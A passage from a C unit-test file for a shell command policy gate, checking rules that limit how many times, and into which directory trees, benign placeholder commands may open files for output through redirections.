  CHECK(pair.first_owner == pair.second_owner);
  joined.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &joined, 1) == SG_OK);
  check(gate, "emit row <tree/input >tree/output", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4799);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  check(gate, "cd /project/tree && inspect row <nested/item", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4799);
  check(gate, "cd /outside && inspect row <nested/item", SG_EFFECT_NO_MATCH, 0,
        0);
  rule.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cd /outside && inspect row <nested/item", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4799);
  check(gate, "cd /outside; inspect row <nested/item", SG_EFFECT_NO_MATCH, 0,
        0);
  rule.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t invalid = rule;
  invalid.first.path = NULL;
  invalid.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.file_path_match = UINT16_MAX;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = "/project/tree/../elsewhere";
  invalid.first.path_length = sizeof("/project/tree/../elsewhere") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "inspect row <tree/item", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4799);
  invalid.first.file_path_match = SG_EFFECT_PATH_EXACT;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_OK);
  check(gate, "inspect row <tree/../elsewhere", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4799);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_distinct_output_path_budget(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {
      .id = 4825,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN},
      .action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >a >a", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit = check_with_limits(
      gate, ": >a >b", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4825);
  CHECK(hit.first_edge < graph.edge_count);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4825);

  const char *aliases_covered[] = {": >a >./a; : >/project/a", ": <a >b"};
  for (size_t j = 0; j < sizeof aliases_covered / sizeof *aliases_covered; ++j)
    check_with_limits(gate, aliases_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *aliases_unproved[] = {": >a >/elsewhere/a", ": >a >aa"};
  for (size_t j = 0; j < sizeof aliases_unproved / sizeof *aliases_unproved;
       ++j)
    check_with_limits(gate, aliases_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4825);

  const char *branch_covered[] = {"if probe; then : >a >a; else : >b >b; fi",
                                  "false && : >a; : >b"};
  for (size_t j = 0; j < sizeof branch_covered / sizeof *branch_covered; ++j)
    check_with_limits(gate, branch_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *branch_unproved[] = {"if probe; then : >a; else : >b; fi; : >b",
                                   ": >a; : >b"};
  for (size_t j = 0; j < sizeof branch_unproved / sizeof *branch_unproved; ++j)
    check_with_limits(gate, branch_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4825);

  const char *setup_covered[] = {"{ :; } >a <input", ": >a 1>&- 2>/project/a"};
  for (size_t j = 0; j < sizeof setup_covered / sizeof *setup_covered; ++j)
    check_with_limits(gate, setup_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *setup_unproved[] = {"{ : >a; } >b", ": >a <input || : >b",
                                  ": >a >b 1>&-"};
  for (size_t j = 0; j < sizeof setup_unproved / sizeof *setup_unproved; ++j)
    check_with_limits(gate, setup_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4825);

  const char *dups_covered[] = {": &>a", ": 3>a 1>&3-", "emit x &>a >a"};
  for (size_t j = 0; j < sizeof dups_covered / sizeof *dups_covered; ++j)
    check_with_limits(gate, dups_covered[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *dups_unproved[] = {": &>a >b", ": 3>a 1>&3-; : >b"};
  for (size_t j = 0; j < sizeof dups_unproved / sizeof *dups_unproved; ++j)
    check_with_limits(gate, dups_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4825);

  sg_effect_rule_t two = rule;
  two.action = SG_EFFECT_REQUIRE_AT_MOST_TWO_FILE_TARGETS;
  CHECK(sg_gate_set_effect_rules(gate, &two, 1) == SG_OK);
  check_with_limits(gate, ": >a >b >a; : >b >a", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, ": >a >b >c", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4825);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  CHECK(sg_gate_set_effect_rules(gate, &two, 1) == SG_OK);
  check_with_limits(gate, "if probe; then : >a >b; else : >c >d; fi", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "if probe; then : >a >b; else : >a >c; fi; : >a",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "if probe; then : >a >b; else : >a >c; fi; : >b",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4825);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t tree = rule;
  tree.first.path = "/project/tree";
  tree.first.path_length = sizeof("/project/tree") - 1u;
  tree.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &tree, 1) == SG_OK);
  check_with_limits(gate, ": >tree/a >trees/a >other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >tree/a >tree/b >trees/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4825);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t outside = tree;
  outside.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &outside, 1) == SG_OK);
  check_with_limits(gate, ": >tree/a >tree/b >trees/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >tree/a >trees/a >other", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4825);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t exact = rule;
  exact.first.path = "/project/a";
  exact.first.path_length = sizeof("/project/a") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &exact, 1) == SG_OK);
  check_with_limits(gate, ": >a >b >a; : >a >other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *selected_owner = command_policy("emit private");
  sg_effect_rule_t selected = rule;
  selected.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  selected.first.owner_policy = selected_owner;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(gate, "emit public >a >b; emit private >>a &>b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit private &>a >b", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4825);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(selected_owner);

  const char *unknown_covered[] = {"exit 0; : >a >b", "false && : >a >b"};
  for (size_t j = 0; j < sizeof unknown_covered / sizeof *unknown_covered; ++j)
    check_with_limits(gate, unknown_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *unknown_unproved[] = {": >\"$target\" >a", ": >a & : >b"};
  for (size_t j = 0; j < sizeof unknown_unproved / sizeof *unknown_unproved;
       ++j)
    check_with_limits(gate, unknown_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4825);

  const char legacy[] = ": >a >b";
  CHECK(shell_dep_graph_parse(legacy, sizeof legacy - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t missing;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &missing) ==
        SG_OK);
  CHECK(missing.status == SG_EFFECT_UNKNOWN && missing.rule_id == 4825 &&
        missing.first_edge == UINT32_MAX);
  check_with_limits(gate, legacy, &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                    4825);

  sg_effect_rule_t invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, ": >a >b", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4825);

  sg_effect_rule_t mixed[] = {rule, rule};
  mixed[0].id = 4820;
  mixed[0].action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS;
  mixed[0].max_attempts = 1;
  CHECK(sg_gate_set_effect_rules(gate, mixed, 2) == SG_OK);
  check_with_limits(gate, ": >a >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4820);
  check_with_limits(gate, ": >a >b", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4825);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  CHECK(sg_gate_set_effect_rules(gate, &two, 1) == SG_OK);
  sg_effect_result_t third =
      check_with_limits(gate, ": >a >b >b; : >a >c", &limits, SG_EFFECT_UNKNOWN,
                        SG_VERDICT_DENY, 4825);
  const shell_dep_doc_t *offending =
      &graph.nodes[graph.edges[third.first_edge].to].doc;
  CHECK(offending->path_len == 1u && offending->path[0] == 'c');
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = two;
    large[j].id = 10000u + j;
  }
  large[RULES - 1u].action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(gate, "if probe; then : >a; else : >b; fi; : >a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  check_with_limits(gate, ": >a >b >c", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 10000);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_scoped_output_attempt_limit(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {
      .id = 4824,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN},
      .action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS,
      .max_attempts = 1,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >a >b >c", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit = check_with_limits(
      gate, ": >a >b >a", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4824);
  CHECK(hit.first_edge < graph.edge_count);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4824);

  const char *sequential_covered[] = {": >a >b; : >c 2>d", ": >a >b; : <a >c"};
  for (size_t j = 0; j < sizeof sequential_covered / sizeof *sequential_covered;
       ++j)
    check_with_limits(gate, sequential_covered[j], &limits, SG_EFFECT_NO_MATCH,
                      0, 0);

  const char *sequential_unproved[] = {": >a >b; : >c >./a",
                                       ": >a 2>b; : >b 2>c"};
  for (size_t j = 0;
       j < sizeof sequential_unproved / sizeof *sequential_unproved; ++j)
    check_with_limits(gate, sequential_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4824);

  const char *branch_covered[] = {"if probe; then : >a >b; else : >a >b; fi",
                                  "if probe; then : >a; else : >b; fi; : >c"};
  for (size_t j = 0; j < sizeof branch_covered / sizeof *branch_covered; ++j)
    check_with_limits(gate, branch_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *branch_unproved[] = {
      "if probe; then : >a >b; else : >c; fi; : >a",
      "if probe; then : >a; else : >b; fi; : >b"};
  for (size_t j = 0; j < sizeof branch_unproved / sizeof *branch_unproved; ++j)
    check_with_limits(gate, branch_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4824);

  const char *combined_covered[] = {": &>a &>b", ": &>>a 2>&- >b"};
  for (size_t j = 0; j < sizeof combined_covered / sizeof *combined_covered;
       ++j)
    check_with_limits(gate, combined_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *combined_unproved[] = {": &>a &>b &>a", ": >a 2>a >b"};
  for (size_t j = 0; j < sizeof combined_unproved / sizeof *combined_unproved;
       ++j)
    check_with_limits(gate, combined_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4824);

  const char *alias_covered[] = {": >/project/a >aa; : >other/a",
                                 ": >./a >/elsewhere/a"};
  for (size_t j = 0; j < sizeof alias_covered / sizeof *alias_covered; ++j)
    check_with_limits(gate, alias_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *alias_unproved[] = {": >a >/project/./a",
                                  ": >/project/a; : >./a"};
  for (size_t j = 0; j < sizeof alias_unproved / sizeof *alias_unproved; ++j)
    check_with_limits(gate, alias_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4824);

  sg_effect_rule_t inside = rule;
  inside.first.path = "/project/tree";
  inside.first.path_length = sizeof("/project/tree") - 1u;
  inside.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &inside, 1) == SG_OK);
  check_with_limits(gate, ": >tree/a >tree/b >trees/a >trees/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >tree/a >tree/b; : >tree/./a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4824);
  check_with_limits(gate, ": >tree >tree", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4824);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t outside = inside;
  outside.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &outside, 1) == SG_OK);
  check_with_limits(gate, ": >tree/a >tree/a >trees/a >trees/b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >tree/a >trees/a; : >trees/a", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4824);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  const char *setup_covered[] = {"{ : >a; } >b", ": >a <input || : >b"};
  for (size_t j = 0; j < sizeof setup_covered / sizeof *setup_covered; ++j)
    check_with_limits(gate, setup_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *setup_unproved[] = {"{ : >a; } >a", ": >a <input || : >a",
                                  ": >a >b <input; : >b"};
  for (size_t j = 0; j < sizeof setup_unproved / sizeof *setup_unproved; ++j)
    check_with_limits(gate, setup_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4824);

  const char *reach_covered[] = {"false && : >a >a; : >a >b",
                                 "exit 0; : >a >a"};
  for (size_t j = 0; j < sizeof reach_covered / sizeof *reach_covered; ++j)
    check_with_limits(gate, reach_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *reach_unproved[] = {": >a || : >a", ": >a && : >b >a"};
  for (size_t j = 0; j < sizeof reach_unproved / sizeof *reach_unproved; ++j)
    check_with_limits(gate, reach_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4824);

  sg_effect_rule_t nonappend = rule;
  nonappend.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  CHECK(sg_gate_set_effect_rules(gate, &nonappend, 1) == SG_OK);
  check_with_limits(gate, ": >>a >>a &>b >a", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, ": >>a &>b >a; : >b", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4824);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *private_emit = command_policy("emit private");
  sg_effect_rule_t selected = rule;
  selected.first.owner_policy = private_emit;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(gate, "emit public >a >a; emit private >a >b", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit private >a >b; emit private >b >c", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4824);
  check_with_limits(gate, "emit \"$mode\" >a >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4824);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(private_emit);

  check_with_limits(gate, ": >\"$target\" >a", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4824);
  CHECK(sg_gate_set_effect_rules(gate, &inside, 1) == SG_OK);
  check_with_limits(gate, ": >tree/sub/../a >other", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4824);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  const char uncaptured[] = ": >a >b";
  CHECK(shell_dep_graph_parse(uncaptured, sizeof uncaptured - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t missing;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &missing) ==
        SG_OK);
  CHECK(missing.status == SG_EFFECT_UNKNOWN && missing.rule_id == 4824 &&
        missing.first_edge == UINT32_MAX);
  check_with_limits(gate, uncaptured, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, ": >a & : >b", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4824);

  check_with_limits(gate, ": >a >b; : >b >c", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4824);
  sg_effect_result_t keyed_hit =
      check_with_limits(gate, ": >a >b; : >c >b", &limits, SG_EFFECT_UNKNOWN,
                        SG_VERDICT_DENY, 4824);
  const shell_dep_doc_t *offending =
      &graph.nodes[graph.edges[keyed_hit.first_edge].to].doc;
  CHECK(offending->path_len == 1u && offending->path[0] == 'b');

  sg_effect_rule_t mixed[] = {inside, outside};
  mixed[0].id = 4820;
  CHECK(sg_gate_set_effect_rules(gate, mixed, 2) == SG_OK);
  check_with_limits(gate, ": >tree/a >tree/b >other >other", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4824);
  check_with_limits(gate, ": >tree/a >tree/a >other >elsewhere", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = inside;
    large[j].id = 10000u + j;
    large[j].max_attempts = (uint8_t)(3u + j % 6u);
  }
  large[RULES - 1u].max_attempts = 1;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(gate, ": >tree/a >tree/b; : >tree/a >tree/c", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  check_with_limits(gate, ": >tree/a >tree/b; : >tree/c >tree/d", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t capped = rule;
  capped.max_attempts = 2;
  CHECK(sg_gate_set_effect_rules(gate, &capped, 1) == SG_OK);
  check_with_limits(gate, "if probe; then : >a >b; else : >a >b; fi; : >a >b",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "if probe; then : >a >b; else : >c; fi; : >b >d >b",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4824);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_output_open_attempt_limit(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, ":");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  sg_effect_rule_t rule = {
      .id = 4823,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_OUTPUT_OPEN,
                .path = "/project/log",
                .path_length = sizeof("/project/log") - 1u},
      .action = SG_EFFECT_REQUIRE_BOUNDED_ATTEMPTS,
      .max_attempts = 1,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, ": >log", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit = check_with_limits(
      gate, ": >log >log", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4823);
  CHECK(hit.first_edge < graph.edge_count);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_FD_OPEN);
  CHECK(graph.edges[hit.first_edge].from == hit.first_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4823);

  const char *branch_covered[] = {"if probe; then : >log; else : >log; fi",
                                  "false && : >log; : >log"};
  for (size_t j = 0; j < sizeof branch_covered / sizeof *branch_covered; ++j)
    check_with_limits(gate, branch_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *branch_unproved[] = {": >log; : >log",
                                   "if probe; then : >log; fi; : >log"};
  for (size_t j = 0; j < sizeof branch_unproved / sizeof *branch_unproved; ++j)
    check_with_limits(gate, branch_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4823);

  const char *overwrite_covered[] = {": >log >receipt", ": >receipt >log"};
  for (size_t j = 0; j < sizeof overwrite_covered / sizeof *overwrite_covered;
       ++j)
    check_with_limits(gate, overwrite_covered[j], &limits, SG_EFFECT_NO_MATCH,
                      0, 0);

  const char *overwrite_unproved[] = {": >log >receipt; : >log",
                                      ": >log >receipt >log"};
  for (size_t j = 0; j < sizeof overwrite_unproved / sizeof *overwrite_unproved;
       ++j)
    check_with_limits(gate, overwrite_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4823);

  const char *fd_covered[] = {": >log 2>&1", ": 3>log 1>&3-", ": >log 1>&-"};
  for (size_t j = 0; j < sizeof fd_covered / sizeof *fd_covered; ++j)
    check_with_limits(gate, fd_covered[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *fd_unproved[] = {": >log 2>&1 >log", ": >log 1>&-; : >log"};
  for (size_t j = 0; j < sizeof fd_unproved / sizeof *fd_unproved; ++j)
    check_with_limits(gate, fd_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4823);

  const char *path_covered[] = {": >log >logger", ": >logs/log >log",
                                ": <log >log"};
  for (size_t j = 0; j < sizeof path_covered / sizeof *path_covered; ++j)
    check_with_limits(gate, path_covered[j], &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char *path_unproved[] = {": >./log >/project/log",
                                 ": >log; : >/project/./log"};
  for (size_t j = 0; j < sizeof path_unproved / sizeof *path_unproved; ++j)
    check_with_limits(gate, path_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4823);

  const char *group_covered[] = {"{ :; :; } >log",
                                 "if probe; then :; else :; fi >log"};
  for (size_t j = 0; j < sizeof group_covered / sizeof *group_covered; ++j)
    check_with_limits(gate, group_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *group_unproved[] = {"{ : >log; } >log",
                                  "if probe; then : >log; else :; fi >log"};
  for (size_t j = 0; j < sizeof group_unproved / sizeof *group_unproved; ++j)
    check_with_limits(gate, group_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4823);

  const char *setup_covered[] = {": >log <file", ": >log <file || : >receipt"};
  for (size_t j = 0; j < sizeof setup_covered / sizeof *setup_covered; ++j)
    check_with_limits(gate, setup_covered[j], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);

  const char *setup_unproved[] = {": >log <file || : >log",
                                  ": >log <file; : >log"};
  for (size_t j = 0; j < sizeof setup_unproved / sizeof *setup_unproved; ++j)
    check_with_limits(gate, setup_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4823);

  const char *unreachable_covered[] = {"exit 0; : >log >log",
                                       ": >log; true || : >log"};
  for (size_t j = 0;
       j < sizeof unreachable_covered / sizeof *unreachable_covered; ++j)
    check_with_limits(gate, unreachable_covered[j], &limits, SG_EFFECT_NO_MATCH,
                      0, 0);

  const char *unreachable_unproved[] = {": >log || : >log", ": >log && : >log"};
  for (size_t j = 0;
       j < sizeof unreachable_unproved / sizeof *unreachable_unproved; ++j)
    check_with_limits(gate, unreachable_unproved[j], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 4823);

  for (uint8_t cap = 1; cap <= SG_EFFECT_MAX_ATTEMPTS; ++cap) {
    sg_effect_rule_t bounded = rule;
    bounded.max_attempts = cap;
    CHECK(sg_gate_set_effect_rules(gate, &bounded, 1) == SG_OK);
    char source[128] = ":";
    for (unsigned j = 0; j < cap; ++j)
      strcat(source, " >log");
    check_with_limits(gate, source, &limits, SG_EFFECT_NO_MATCH, 0, 0);
    strcat(source, " >log");
    check_with_limits(gate, source, &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                      4823);
  }
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t bounded = rule;
  bounded.max_attempts = 3;
  CHECK(sg_gate_set_effect_rules(gate, &bounded, 1) == SG_OK);
  check_with_limits(gate,
                    "if probe; then : >log >log; else : >log >log; fi; : >log",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then : >log >log; else : >log; fi; : >log >log",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4823);
